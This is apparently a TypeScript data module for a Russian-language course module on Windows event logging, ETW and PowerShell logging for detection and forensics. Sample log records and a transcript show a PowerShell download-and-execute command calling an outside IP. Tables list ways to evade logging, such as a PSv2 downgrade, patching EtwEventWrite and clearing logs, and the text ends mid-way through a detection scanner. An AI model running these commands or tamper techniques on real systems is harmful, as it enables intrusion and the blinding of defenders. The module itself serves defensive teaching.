import type { Module } from '@/data/types';

export const m05: Module = {
  id: 'm05',
  title: 'Журналы Windows и ETW',
  tagline: 'EventLog изнутри, Security-категории, ETW-конвейер и PowerShell-логирование.',
  icon: 'ScrollText',
  category: 'windows',
  chapters: [
    {
      id: 'm05-ch1',
      title: 'Архитектура журналирования',
      summary: 'Служба EventLog, каналы и провайдеры, внутренности .evtx, retention и очистка, WEF.',
      blocks: [
        { type: 'p', text: 'Журналирование Windows построено вокруг службы **Windows Event Log** (`eventlog`, запускается как svchost-процесс). Приложения и компоненты системы не пишут в файлы напрямую: они публикуют события через **провайдеры** (Event Tracing providers + Manifest-based),а служба раскладывает их по каналам. Понимание этой схемы объясняет, почему одни события надёжны, а другие зависят от настроек и состояния служб.' },
        { type: 'sub', text: 'Каналы журналов' },
        { type: 'p', text: 'Каналы делятся на два уровня: **Windows Logs** (Application, Security, System, Setup, ForwardedEvents) и **Applications and Services Logs** — сотни операционных каналов компонентов (PowerShell, Sysmon, TerminalServices, WMI-Activity и т.д.). У каждого канала свои права доступа: Security читается только с привилегией **SeSecurityPrivilege**.' },
        { type: 'table', head: ['Канал', 'Файл в winevt\\Logs', 'Что содержит'], rows: [
          ['Security', 'Security.evtx', 'Аудит: входы, процессы, объекты, политики'],
          ['System', 'System.evtx', 'Службы, драйверы, питание, очистка'],
          ['Application', 'Application.evtx', 'События приложений и сбои'],
          ['PowerShell', 'Microsoft-Windows-PowerShell%4Operational.evtx', 'Скрипт-блоки, модули, транскрипты'],
          ['Sysmon', 'Microsoft-Windows-Sysmon%4Operational.evtx', 'Телеметрия процессов, сети, файлов'],
        ] },
        { type: 'sub', text: 'Формат .evtx изнутри' },
        { type: 'p', text: 'Файл .evtx— бинарный контейнер: File Header,затем **chunks** по 64 КиБ, каждый со своим заголовком и контрольной суммой. События хранятся не как XML,а как **binary XML**: структура события описывается шаблонами (template instances),а в записи лежат только подставляемые значения. Это компактно, но требует парсера. Важный форензик-эффект: при ротации старые записи физически остаются в slack space чанков — их вытаскивают инструменты карвинга.' },
        { type: 'list', items: [
          'Основной путь: `C:\\Windows\\System32\\winevt\\Logs`',
          'Архивные и переданные файлы там же: Archive-* и переименованные .evtx',
          'Размер канала и поведение при переполнении — свойства канала (retention: overwrite / archive)',
          'Журнал живёт в формате ESE-подобного хранилища: повреждение чанка не убивает весь файл',
        ] },
        { type: 'code', title: 'Управление каналами через wevtutil', lang: 'cmd', code: 'wevtutil el\nwevtutil gl Security\nwevtutil qe Security "/q:*[System[(EventID=4624)]]" /f:text /c:5\nwevtutil epl Security C:\\Logs\\Security_backup.evtx' },
        { type: 'sub', text: 'Retention и очистка' },
        { type: 'callout', variant: 'warn', title: '1102 и 104 — очистка каналов', text: 'Очистка журнала требует привилегий аудита. Появление Security 1102 и System 104 вне регламента — инцидент, а не «сервисное действие». После очистки файл не обнуляется физически: старые записи остаются в чанках, и их можно извлечь парсерами. Также проверяйте 6005/6006— перезапуск службы журнала.' },
        { type: 'p', text: '**WEF** (Windows Event Forwarding) собирает события с клиентов на коллектор через WinRM:на источнике настраивается подписка, события доставляются в канал ForwardedEvents коллектора. WEF не создаёт новых событий на хосте и не снижает его безопасность, но даёт централизованное хранение, быструю доставку критичных ID и защиту от локальной очистки. Ограничения — объём трафика и требования к настройке.' },
      ],
    },
    {
      id: 'm05-ch2',
      title: 'Аудит и Security-журнал',
      summary: 'Advanced Audit Policy, командная строка в 4688, Logon Types, SubStatus и SACL для 4663.',
      blocks: [
        { type: 'p', text: 'Security-журнал наполняется только тем, что включено в **политике аудита**. По умолчанию клиентские Windows пишут минимум; контроллеры домена — больше. Первый шаг любого detection engineering— привести аудит к стандарту.' },
        { type: 'sub', text: 'Advanced Audit Policy' },
        { type: 'list', items: [
          '**Logon/Logoff**: 4624, 4625, 4634, 4647, 4648, 4778, 4779 — фундамент всех расследований',
          '**Account Management**: 4720-4742, 4756, 4765, 4781 — учётки и группы',
          '**Process Creation**: 4688, 4689 — телеметрия исполнения',
          '**Directory Service Changes**: 5136, 5137, 5141 — изменения AD (обязателен на DC)',
          '**Object Access**: 4663, 4657 — доступ к файлам и реестру через SACL',
          '**Policy Change**: 4719, 4946, 4907 — изменения защитных настроек',
        ] },
        { type: 'code', title: 'Просмотр и включение категорий', lang: 'cmd', code: 'auditpol /get /category:*\nauditpol /set /subcategory:"Process Creation" /success:enable /failure:enable\nauditpol /set /subcategory:"File System" /success:enable /failure:enable' },
        { type: 'p', text: 'Для командной строки в 4688 включите GPO: Administrative Templates→ System→ Audit Process Creation→ **Include command line in process creation events**. Дублирующий ключ реестра: `HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\Audit\\ProcessCreationIncludeCmdLine_Enabled` = 1.Без этого 4688 теряет главную ценность.' },
        { type: 'sub', text: 'Logon Types— карта источников входа' },
        { type: 'table', head: ['Type', 'Название', 'Типичный источник'], rows: [
          ['2', 'Interactive', 'Консольный вход на машину'],
          ['3', 'Network', 'SMB, HTTP, WMI, сетевые подключения'],
          ['5', 'Service', 'Запуск службы под учёткой'],
          ['7', 'Unlock', 'Разблокировка рабочей станции'],
          ['8', 'NetworkCleartext', 'Пароль в открытом виде (редко, опасно)'],
          ['9', 'NewCredentials', '`runas /netonly` — клон токена с другими кредами'],
          ['10', 'RemoteInteractive', 'RDP-вход'],
        ] },
        { type: 'p', text: 'В **4625** поле SubStatus точно расшифровывает отказ: 0xC0000064— пользователя не существует, 0xC000006A— неверный пароль, 0xC0000072— учётка отключена, 0xC0000234— заблокирована, 0xC0000071— пароль истёк. Это позволяет отличать спрей по несуществующим именам от брут-форса. В **4624** дополнительно смотрите Authentication Package (Negotiate/Kerberos/NTLM) и ElevatedToken.' },
        { type: 'sub', text: 'SACL и 4663' },
        { type: 'p', text: '4663 возникает только там, где настроен **SACL** — системный ACL аудита. Политика может задавать SACL на системные объекты (Audit File System, Audit Registry),а точечные SACL ставят на чувствительные пути: кусты SAM/SYSTEM,каталоги с секретами, ключи автозапуска. Без SACL Object Access остаётся пустым — это самая частая причина «у нас нет 4663».' },
        { type: 'callout', variant: 'tip', title: 'Правило шума', text: 'Включайте адресно: Process Creation и Logon/Logoff везде, DS Changes на DC, Privilege Use только на серверах. Полный аудит «всего» убивает детект объёмом и скрывает реальные аномалии.' },
      ],
    },
    {
      id: 'm05-ch3',
      title: 'ETW: конвейер телеметрии',
      summary: 'Provider, controller, consumer; kernel-провайдеры, Threat-Intelligence, AutoLogger и тампер.',
      blocks: [
        { type: 'p', text: '**ETW** (Event Tracing for Windows)— низкоуровневый конвейер, из которого питаются почти все современные источники телеметрии, включая Sysmon и EDR.Ключевое свойство: события существуют в памяти и не пишутся на диск, пока сессия не подключена к потребителю. Значит, «отключить телеметрию» часто означает лишь вмешаться в сессию.' },
        { type: 'cards', items: [
          { title: 'Provider', text: 'Источник событий: манифест-провайдеры компонентов и kernel-провайдеры. Публикуют события в сессию по GUID.' },
          { title: 'Controller', text: 'Управляет сессией: запускает, настраивает флаги провайдеров, останавливает. Классический инструмент — logman,программно — StartTrace.' },
          { title: 'Consumer', text: 'Читает события: пишет в .etl-файл, пересылает в реальном времени или обрабатывает (EventLog service,EDR-агенты).' },
        ] },
        { type: 'sub', text: 'Kernel-провайдеры' },
        { type: 'list', items: [
          'Microsoft-Windows-Kernel-Process — создание/завершение процессов и потоков',
          'Microsoft-Windows-Kernel-File и Kernel-Network — файловые и сетевые операции',
          'Microsoft-Windows-Kernel-Registry — операции с реестром',
          'Microsoft-Windows-Kernel-Audit-API-Calls — вызовы OpenProcess, VirtualAlloc и подобных API',
          'Microsoft-Windows-DNS-Client — DNS-запросы процессов',
        ] },
        { type: 'code', title: 'Контроль сессий через logman', lang: 'cmd', code: 'logman query providers\nlogman create trace ProcTrace -p "Microsoft-Windows-Kernel-Process" 0x10 -o C:\\traces\\proc.etl -ets\nlogman stop ProcTrace -ets' },
        { type: 'sub', text: 'Threat-Intelligence и AutoLogger' },
        { type: 'p', text: '**Microsoft-Windows-Threat-Intelligence** — защищённый kernel-провайдер, который видит инъекции, аллокации RWX и манипуляции с памятью. Доступ к нему требует подписанного Microsoft драйвера и PPL-статуса — поэтому полноценный EDR невозможен без драйвера, а атакующий не может просто подписаться на TI-провайдер из user-mode.' },
        { type: 'p', text: '**AutoLogger** запускает ETW-сессию при загрузке системы до входа пользователя. Конфигурации лежат в `HKLM\\SYSTEM\\CurrentControlSet\\Control\\WMI\\Autologger`; Sysmon использует именно AutoLogger— поэтому видит события с ранней стадии загрузки. Атакующие симметрично заводят собственные AutoLogger-сессии или выключают чужие, вырезая ключи из реестра.' },
        { type: 'sub', text: 'Тампер ETW' },
        { type: 'list', items: [
          '`logman stop` или программная остановка сессии — требует прав, но мгновенно глушит потребителя',
          'Патч **EtwEventWrite** в памяти процесса (запись ret вместо пролога) — популярный трюк обхода ETW-логирования в вредоносных лоадерах',
          'Отключение AutoLogger-ключей и выгрузка провайдеров',
          'Работа в процессе, у которого провайдеры сняты манифестом (unregister)',
        ] },
        { type: 'callout', variant: 'danger', title: 'Детект тампера', text: 'Падение потока событий Sysmon(пары 4/255),неожиданные изменения в Autologger-ветке реестра (Sysmon 13),вызовы патча EtwEventWrite видны через Sysmon 10 по CallTrace на ntdll.Мониторинг «пульса» телеметрии обязателен: молчащий хост — тоже алерт.' },
      ],
    },
    {
      id: 'm05-ch4',
      title: 'PowerShell-логирование',
      summary: '400/600/800 против 4100-4106, Transcription, включение через GPO и детект обходов.',
      blocks: [
        { type: 'p', text: 'PowerShell пишет в несколько журналов. **Windows PowerShell** (legacy) содержит 400/600/800;**PowerShellCore/Operational** (PS7) и новый Windows PowerShell 5.1 Operational пишут 4100-4106.Практическую ценность решают три политики: Module Logging, Script Block Logging, Transcription.' },
        { type: 'table', head: ['Событие', 'Что даёт', 'Условие'], rows: [
          ['400/600', 'Старт и остановка движка, версия, хост', 'Всегда, legacy-канал'],
          ['800', 'Детали выполнения в старом формате', 'Module Logging'],
          ['4103', 'Вызовы и параметры модулей', 'Module Logging'],
          ['4104', 'Код скрипт-блока, включая деобфусцированный', 'Script Block Logging'],
          ['4105/4106', 'Границы транскрипта', 'Transcription'],
        ] },
        { type: 'sub', text: 'Включение через GPO' },
        { type: 'list', items: [
          '**Module Logging**: Turn on Module Logging, в список модулей ставьте `*`',
          '**Script Block Logging**: Turn on PowerShell Script Block Logging — главный источник',
          '**Transcription**: Turn on PowerShell Transcription + OutputDirectory на защищённый шар',
          'PS7 читает те же политики; проверяйте оба пути политик (PowerShell и PowerShellCore)',
        ] },
        { type: 'code', title: 'Ключи политик PowerShell', lang: 'reg', code: 'HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ModuleLogging\\EnableModuleLogging = 1\nHKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ModuleLogging\\ModuleNames = *\nHKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging\\EnableScriptBlockLogging = 1\nHKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\Transcription\\EnableTranscripting = 1' },
        { type: 'sub', text: 'Transcription' },
        { type: 'p', text: 'Transcript пишет каждую команду и её вывод в текстовый файл: заголовок с пользователем и хостом, далее стенограмма, в конце футер. По умолчанию файл лежит в Documents пользователя, при GPO— в заданном каталоге. Для расследования это единственный источник, где видно и **что выполнили**, и **что вернулось**.' },
        { type: 'sub', text: 'Обходы и их детект' },
        { type: 'table', head: ['Обход', 'Механика', 'Детект'], rows: [
          ['Downgrade до PSv2', 'powershell.exe -version 2: нет 4104', 'Событие 400 с EngineVersion 2.0'],
          ['Обфускация', 'base64, сжатие, конкатенация ломают сигнатуры', '4104 пишет итоговый блок после компиляции'],
          ['Отключение логов', 'правка политик в реестре или память процесса', 'Sysmon 13 на ветку Policies\\Microsoft\\Windows\\PowerShell'],
          ['Удаление журнала', 'очистка канала после работы', '1102/104 и анализ slack space .evtx'],
        ] },
        { type: 'callout', variant: 'tip', title: 'Защита глубже логов', text: 'Логи фиксируют, но не останавливают. Дополняйте их **Constrained Language Mode**, AppLocker на консоли PowerShell и JEA для админ-задач: тогда даже обход телеметрии не даст исполнить произвольный код.' },
      ],
    },
    {
      id: 'm05-ch5',
      title: 'Форензика .evtx: парсинг и охота',
      summary: 'python-evtx, EvtxECmd, Chainsaw, Hayabusa и готовые рецепты охоты по каналам.',
      blocks: [
        { type: 'p', text: '.evtx парсится офлайн — работайте только с копиями: снимайте всю папку `C:\\Windows\\System32\\winevt\\Logs` вместе с Archive-*.Правило форензики: оригиналы монтируете read-only,анализ ведёте на дубликатах, хэшируете всё.' },
        { type: 'list', items: [
          '**python-evtx** — библиотека и evtx_dump: гибкий скриптовый парсинг binary XML',
          '**EvtxECmd** (Eric Zimmerman) — точный разбор в CSV/JSON с маппингом полей',
          '**Chainsaw** — Rust-инструмент: Sigma-правила и встроенные hunt-правила на лету',
          '**Hayabusa** — быстрый rule engine с уровнем критичности и готовыми отчётами',
        ] },
        { type: 'code', title: 'EvtxECmd: экспорт в CSV', lang: 'cmd', code: 'EvtxECmd.exe -f C:\\Logs\\Security.evtx --csv C:\\out --csvf sec.csv\nEvtxECmd.exe -f C:\\Logs\\System.evtx --csv C:\\out --csvf sys.csv' },
        { type: 'code', title: 'Chainsaw: Sigma и поиск', lang: 'cmd', code: 'chainsaw hunt C:\\Logs -s sigma-rules/ --mapping mappings/sigma-event-logs-all.yml -o C:\\out\\hunt\nchainsaw search C:\\Logs -e "4625" -e "4688"' },
        { type: 'code', title: 'Hayabusa: таймлайн', lang: 'cmd', code: 'hayabusa.exe csv-timeline -d C:\\Logs -o C:\\out\\timeline.csv\nhayabusa.exe json-timeline -d C:\\Logs -o C:\\out\\timeline.json' },
        { type: 'sub', text: 'Рецепты охоты' },
        { type: 'code', title: 'Брут-форс: топ целей по 4625', lang: 'powershell', code: 'Import-Csv C:\\out\\sec.csv | Where-Object { $_.EventID -eq 4625 } |\n  Group-Object TargetUserName, IpAddress | Sort-Object Count -Descending |\n  Select-Object -First 10 Count, Name' },
        { type: 'code', title: 'Lateral movement: сетевые входы', lang: 'powershell', code: 'Import-Csv C:\\out\\sec.csv | Where-Object { $_.EventID -eq 4624 -and $_.LogonType -eq 3 } |\n  Group-Object TargetUserName, WorkstationName | Sort-Object Count -Descending |\n  Select-Object -First 15 Count, Name' },
        { type: 'code', title: 'Закрепление: службы, задачи, реестр, WMI', lang: 'powershell', code: 'Import-Csv C:\\out\\all.csv | Where-Object { ($_.EventID -in @(7045, 4697, 4698, 4702)) -or ($_.EventID -in @(13, 19, 21) -and $_.Channel -match "Sysmon") } |\n  Sort-Object TimeCreated | Select-Object TimeCreated, EventID, Hostname, Details' },
        { type: 'callout', variant: 'warn', title: 'Часовые пояса', text: 'В .evtx время хранится в UTC (FILETIME). EvtxECmd отдаёт UTC,а Get-WinEvent— локальное время машины анализа. Смешение таймзон — типовая ошибка при построении timeline;приводите всё к UTC и помечайте источник.' },
        { type: 'p', text: 'Финальный шаг — склеить каналы в единый timeline и искать каскады: 4624 Type 3→ 5145→ 4688→ 7045/4698→ 1102.Каждый переход — смена стадии атаки; аномалия на стыке каналов надёжнее, чем одиночное событие.' },
      ],
    },
    {
      id: 'm05-ch6',
      title: 'ETW изнутри: провайдеры и каналы',
      summary: 'logman query providers, keyword-маски, сессия на несколько провайдеров, tracerpt по .etl, издатели против провайдеров, разведка живых сессий.',
      blocks: [
        { type: 'p', text: 'ch3 показал схему ETW:провайдер публикует события в сессию, controller управляет сессией, consumer пишет их в .etl.Здесь — практика этого конвейера: как перечислить всех провайдеров, собрать сессию сразу на несколько источников, прочитать .etl штатным tracerpt и не остаться с пустым файлом. Навык нужен в двух ролях: охота (нужного источника нет в evtx— включаем провайдера руками) и реагирование (краткосрочный сбор на живом хосте, когда Sysmon отсутствует).' },
        { type: 'sub', text: 'Полный каталог провайдеров' },
        { type: 'p', text: 'logman query providers печатает всех зарегистрированных ETW-провайдеров с GUID— их больше тысячи. GUID— единственный устойчивый ключ провайдера: в XML-фрагменте .etl события ссылаются именно на GUID,а не на имя ( имя может отсутствовать, если на машине разбора нет манифеста). Через GUID ищут документацию: какой keyword включает какую группу событий.' },
        { type: 'code', title: 'logman query providers: список и детали', lang: 'cmd', code: `:: Полный список (порядка 1200 строк): имя + GUID
logman query providers

Имя                                    GUID
-------------------------------------------------------------------------------
Microsoft-Windows-Kernel-Process       {22FB2CD6-0E7B-422B-A0C7-2FAD1FD0E716}
Microsoft-Windows-Kernel-File          {EDD08927-9CC4-4E65-B970-C2560FB5C289}
Microsoft-Windows-PowerShell           {A0C1853B-5C40-4B15-8B6F-4B6C0B2E1A9F}
Microsoft-Windows-Sysmon               {5770385F-C22A-43E0-BF4C-06F5698FFBD9}
Microsoft-Windows-DNS-Client           {1C95126E-7EEA-49A9-A3FE-A378B03DDB4D}

:: Детали одного провайдера: уровни и ключевые слова (keywords)
logman query providers Microsoft-Windows-Kernel-Process

Имя:             Microsoft-Windows-Kernel-Process
GUID:            {22FB2CD6-0E7B-422B-A0C7-2FAD1FD0E716}
Ключевые слова:
  WINEVENT_KEYWORD_PROCESS   0x0000000000000010   <- процессы
  WINEVENT_KEYWORD_THREAD    0x0000000000000020   <- потоки
  WINEVENT_KEYWORD_IMAGE     0x0000000000000040   <- загрузка образов (DLL)` },
        { type: 'p', text: 'Для kernel-провайдеров keywordобязателен: событие публикуется в сессию, только если маска сессии его включает. Сессия, подписанная на Kernel-Processбез 0x10,будет молчать — первая причина «пустого .etl».Манифест-провайдеры (PowerShell, Sysmon)устроены проще: 0xffffffffозначает «все события».' },
        { type: 'sub', text: 'Сессия на несколько провайдеров' },
        { type: 'p', text: 'Три правила, из-за которых сессии оказываются пустыми или битыми. Первое: kernel-провайдерам нужна keyword-маска. Второе: файл .etlполучает финальный заголовок только при корректной остановке сессии — не останешься с читаемым файлом, если убить процесс. Третье: при всплеске событий буферы сессии переполняются и события теряются — для точных подсчётов поднимайте число буферов (-nb/-nt).' },
        { type: 'code', title: 'Сессия на два провайдера: собрать, посмотреть, остановить', lang: 'cmd', code: `:: Kernel-процессы (маска 0x10) + весь PowerShell (маска 0xffffffff)
logman create trace corp_cap ^
  -p {22FB2CD6-0E7B-422B-A0C7-2FAD1FD0E716} 0x10 ^
  -p {A0C1853B-5C40-4B15-8B6F-4B6C0B2E1A9F} 0xffffffff ^
  -o C:\\\\traces\\\\corp_cap.etl -ets

:: Состояние живой сессии (провайдеры, маски, буферы)
logman query corp_cap -ets

:: Остановка — иначе .etl останется без финального заголовка
logman stop corp_cap -ets` },
        { type: 'sub', text: 'Чтение .etl: tracerpt' },
        { type: 'p', text: 'tracerptконвертирует .etlв XML/CSV/текст штатно, без сторонних инструментов. XML-вывод структурно совпадает с evtx-записями — те же Systemи EventData,те же привычки разбора, так что весь инструментарий m17применим к фрагментам после извлечения.' },
        { type: 'code', title: 'tracerpt: конвертация и фрагмент записи', lang: 'cmd', code: `tracerpt C:\\\\traces\\\\corp_cap.etl -o C:\\\\traces\\\\cap.xml -of xml

:: Фрагмент cap.xml: событие 4104 из PowerShell-провайдера
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <Provider Name="Microsoft-Windows-PowerShell" Guid="{a0c1853b-5c40-4b15-8b6f-4b6c0b2e1a9f}"/>
    <EventID>4104</EventID>
    <TimeCreated SystemTime="2024-06-07T08:41:30.114811Z"/>
  </System>
  <EventData>
    <Data Name="MessageNumber">1</Data>
    <Data Name="MessageTotal">1</Data>
    <Data Name="ScriptBlockText">Get-Process | Out-String</Data>
    <Data Name="Path" />
  </EventData>
</Event>` },
        { type: 'sub', text: 'Манифест-издатели против ETW-провайдеров' },
        { type: 'p', text: 'wevtutil epперечисляет издателей EventLog (manifest-based):у каждого есть метаданные сообщений и привязка к каналам — это то, что рендерит текст события в evtx. logman query providersперечисляет ETW-провайдеров с GUID— это то, что питает сессии. Пересечение имён большое, но реестры разные: событие 4624публикует издатель Microsoft-Windows-Security-Auditing;подписаться на него как на ETW-провайдера нельзя. Правило: разбор evtx— издатели (wevtutil gp),сбор в реальном времени — провайдеры (logman).' },
        { type: 'code', title: 'Издатели: список и метаданные', lang: 'cmd', code: `:: Издатели EventLog (манифесты)
wevtutil ep | findstr /i "Security Sysmon PowerShell"

:: Метаданные издателя: уровни, события, каналы, тексты сообщений
wevtutil gp "Microsoft-Windows-Security-Auditing"

Имя: Microsoft-Windows-Security-Auditing
GUID: {54849625-5478-4994-A5BA-3E3B0328C30D}
Каналы: Security
События: 1100, 1102, 4624, 4625, 4672, 4688, ...` },
        { type: 'sub', text: 'Живые сессии: разведка и гигиена' },
        { type: 'p', text: 'На живом хосте сессии — часть поверхности атаки и часть вашей гигиены. logman query -etsпоказывает работающие сессии: системные (EventLog-Security, Diagtrack),продукты (Sysmon Trace,агенты) и всё нестандартное. Короткие случайные имена, отладочные названия, сессии без владельца-службы — повод выяснить, кто их создал: AutoLogger-конфигурации лежат в реестре и стартуют при каждой загрузке.' },
        { type: 'code', title: 'Список живых сессий и AutoLogger-конфигурации', lang: 'cmd', code: `logman query -ets

Имя                       Статус
----------------------------------------------------
EventLog-Security         Работает
Sysmon Trace              Работает
Diagtrack-Consumer        Работает
ntkerneltrace             Работает    <- ручная kernel-сессия: кто и зачем?

:: AutoLogger-сессии стартуют при загрузке — проверяем список:
reg query HKLM\\\\SYSTEM\\\\CurrentControlSet\\\\Control\\\\WMI\\\\Autologger` },
        { type: 'table', head: ['Провайдер', 'Ключ', 'Что даёт для детекта'], rows: [
          ['Kernel-Process', 'keyword 0x10', 'старт/стоп процессов даже при выключенном аудите 4688'],
          ['Kernel-Process', 'keyword 0x40', 'загрузки образов (DLL) — аналогия Sysmon 7 без Sysmon'],
          ['Kernel-File', 'маска файловых операций', 'открытия/записи файлов с процессной привязкой'],
          ['Kernel-Network', 'маска TCP/UDP', 'сетевые события процесса — аналогия Sysmon 3'],
          ['PowerShell', '0xffffffff', 'скрипт-блоки в реальном времени (аналог 4104)'],
          ['DNS-Client', '0xffffffff', 'DNS-запросы с привязкой к процессу'],
        ] },
        { type: 'callout', variant: 'tip', title: 'ETW — для ограниченного по времени сбора', text: 'Включайте сессию перед тестом (Atomic Red Team),останавливайте после и забирайте .etlс хоста. Постоянный сбор на парке хостов — работа WEFи SIEM (m05-ch1),а не logman:сессии не переживают перезагрузку (кроме AutoLogger)и не защищены от остановки.' },
      ],
    },
    {
      id: 'm05-ch7',
      title: 'PowerShell-логирование: 4104 изнутри',
      summary: 'Механика скрипт-блоков: логируется компиляция после деобфускации; фрагменты 4104/4103/транскрипта с разбором полей; обходы и их детект; runnable-сканер.',
      blocks: [
        { type: 'p', text: 'ch4дал карту политик PowerShell;здесь 4104под микроскопом: что именно попадает в событие, почему обфускация не работает, где настоящие пробелы и как выглядит детект каждого обхода. Разбор построен на реальной форме записей канала PowerShell/Operational.' },
        { type: 'sub', text: 'Механика: логируется компиляция, а не исходник' },
        { type: 'p', text: 'Движок PowerShellкомпилирует каждый скрипт-блок перед исполнением: весь скрипт и каждый вложенный блок в фигурных скобках. Перед компиляцией текст блока уходит в ETW-провайдер PowerShell— и оседает в 4104.Из этого следуют три рабочих вывода. Первый: обфускация не спасает — в лог попадает блок ПОСЛЕ декодирования -encи разворачивания конкатенаций. Второй: канал доставки неважен — WMI, WinRM,задачи, интерактив пишутся одинаково, различается лишь поле Path.Третий: то, что не создаёт скрипт-блоков (нативные утилиты, часть .NET-вызовов), в 4104не попадает — их закрывают 4688и EDR.' },
        { type: 'code', title: 'Фрагмент 4104: скрипт-блок, доставленный через -enc', lang: 'xml', code: `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <Provider Name="Microsoft-Windows-PowerShell" Guid="{a0c1853b-5c40-4b15-8b6f-4b6c0b2e1a9f}"/>
    <EventID>4104</EventID>
    <TimeCreated SystemTime="2024-06-07T08:42:05.114Z"/>
    <Execution ProcessID="5028" ThreadID="8020"/>
    <Channel>Microsoft-Windows-PowerShell/Operational</Channel>
  </System>
  <EventData>
    <Data Name="MessageNumber">1</Data>
    <Data Name="MessageTotal">1</Data>
    <Data Name="ScriptBlockText">IEX (New-Object Net.WebClient).DownloadString("http://185.203.116.11/ps.ps1")</Data>
    <Data Name="Path" />
    <Data Name="RunspaceId">f3c0a9e2-11ab-4a6d-9c31-88e2f04b7d10</Data>
  </EventData>
</Event>` },
        { type: 'p', text: 'Разбор полей. ScriptBlockText— итоговый текст блока: хотя атакующий запустил powershell -enc SQBFAFgA...,здесь уже расшифрованная команда. MessageNumber/MessageTotal— блоки крупнее ~32КБ режутся на части; склеивайте по паре RunspaceId + Path,иначе регулярка увидит обрывок. Path— файл-источник; ПУСТО значит интерактивный запуск или вызов через APIбез файла — в том числе из чужого процесса. RunspaceId— идентификатор сессии исполнения: по нему 4104связывается с 4103и 400.' },
        { type: 'table', head: ['Поле 4104', 'Смысл', 'Что проверять'], rows: [
          ['ScriptBlockText', 'итоговый код скрипт-блока (пост-деобфускация)', 'токены -enc, iex, DownloadString, FromBase64String; IOCs-домены'],
          ['Path', 'файл-источник блока', 'пусто при подозрительном коде = закулисный запуск'],
          ['MessageTotal', 'число частей длинного блока', 'больше 1 — склеить по RunspaceId перед поиском'],
          ['RunspaceId', 'сессия исполнения', 'связать 4103/4104/400 одной сессии в цепочку'],
          ['SystemTime', 'UTC-время', 'соотнести с Sysmon 1 того же процесса powershell.exe'],
        ] },
        { type: 'sub', text: '4103 Module Logging:параметры вызовов' },
        { type: 'p', text: '4103пишет вызовы командлетов и их параметры в момент исполнения. Ценность двойная: это дубль 4104,если скрипт-логирование выключено, и источник поля HostApplication— полной команды запуска powershell.exe,включая -enc.Даже когда 4104молчит (движок v2или патч ETW), HostApplicationв 4103часто сохраняет след команды запуска.' },
        { type: 'code', title: 'Фрагмент 4103: ContextInfo с командой запуска', lang: 'xml', code: `<EventData>
  <Data Name="ContextInfo">        Severity = Informational
        Host Name = ConsoleHost
        Host Version = 5.1.19041.1
        Host Application = C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe -nop -w hidden -enc SQBFAFgA...
        Process ID = 5028</Data>
  <Data Name="Payload">CommandInvocation(Invoke-Expression): "Invoke-Expression"
ParameterBinding(Invoke-Expression): name="Command"; value="(New-Object Net.WebClient).DownloadString(...)"</Data>
</EventData>` },
        { type: 'sub', text: 'Transcription:ввод и вывод целиком' },
        { type: 'p', text: 'Транскрипт — единственный источник, где виден и код, и ответ системы: каждая команда и её вывод пишутся в текстовый файл (каталог из GPO,по умолчанию Documents).При разборе инцидента транскрипты ищут по всем пользователям и по сетевым каталогам OutputDirectory.' },
        { type: 'code', title: 'Фрагмент файла транскрипта', lang: 'text', code: `**********************
Windows PowerShell transcript start
Start time: 20240607084205
Username: CORP\\\\svc_backup
RunAs User: CORP\\\\svc_backup
Machine: WS-FIN-04 (Microsoft Windows NT 10.0.19045.0)
Host Application: C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe -nop -w hidden -enc SQBFAFgA...

PS>IEX (New-Object Net.WebClient).DownloadString("http://185.203.116.11/ps.ps1")

**********************
Windows PowerShell transcript end
End time: 20240607084241` },
        { type: 'sub', text: 'Обходы: что ломает логирование и что не ломает' },
        { type: 'table', head: ['Обход', 'Механика', 'Детект'], rows: [
          ['Downgrade до v2', 'powershell.exe -version 2: старый движок без 4104', '400 в legacy-канале с EngineVersion 2.0; на новых сборках v2 удалён'],
          ['Обфускация', 'base64, конкатенация, сжатие ломают сигнатуры на входе', 'не работает: 4104 пишет блок после компиляции'],
          ['Правка политик', 'EnableScriptBlockLogging=0 в реестре', 'Sysmon 13 на HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell'],
          ['Патч EtwEventWrite', 'запись ret в пролог функции в памяти powershell', 'Sysmon 10: OpenProcess к powershell.exe (0x1FFFFF) + CallTrace из стороннего модуля'],
          ['Чистка канала', 'wevtutil cl после работы', '1102/104 и карвинг slack space (m17-ch3)'],
          ['Свой .NET-хост', 'System.Management.Automation из чужого процесса', '400/403 старт движка в legacy-канале; закрывается CLM и EDR'],
        ] },
        { type: 'code', title: 'Запрос 4104 с расшифровкой текста блока', lang: 'powershell', code: `Get-WinEvent -FilterHashtable @{LogName="Microsoft-Windows-PowerShell/Operational"; Id=4104} -MaxEvents 50 |
  Select-Object TimeCreated, @{n="Text";e={
    ([xml]$_.ToXml()).Event.EventData.Data |
      Where-Object Name -eq "ScriptBlockText" |
      ForEach-Object { $_."#text" } }}` },
        { type: 'code', title: 'Сканер подозрительных скрипт-блоков по фрагментам 4104', lang: 'python', runnable: true, code: `import xml.etree.ElementTree as ET

# Фрагменты RenderedXml события 4104 из канала PowerShell/Operational.
# Три записи: -enc/downloadstring, mimikatz и легитимный скрипт админа.
RECORDS = [
"""<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <Provider Name="Microsoft-Windows-PowerShell" Guid="{a0c1853b-5c40-4b15-8b6f-4b6c0b2e1a9f}"/>
    <EventID>4104</EventID>
    <TimeCreated SystemTime="2024-06-07T08:42:05.114Z"/>
  </System>
  <EventData>
    <Data Name="MessageNumber">1</Data>
    <Data Name="MessageTotal">1</Data>
    <Data Name="ScriptBlockText">IEX (New-Object Net.WebClient).DownloadString("http://185.203.116.11/ps.ps1")</Data>
    <Data Name="Path" />
    <Data Name="RunspaceId">f3c0a9e2-11ab-4a6d-9c31-88e2f04b7d10</Data>
  </EventData>
</Event>""",
"""<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
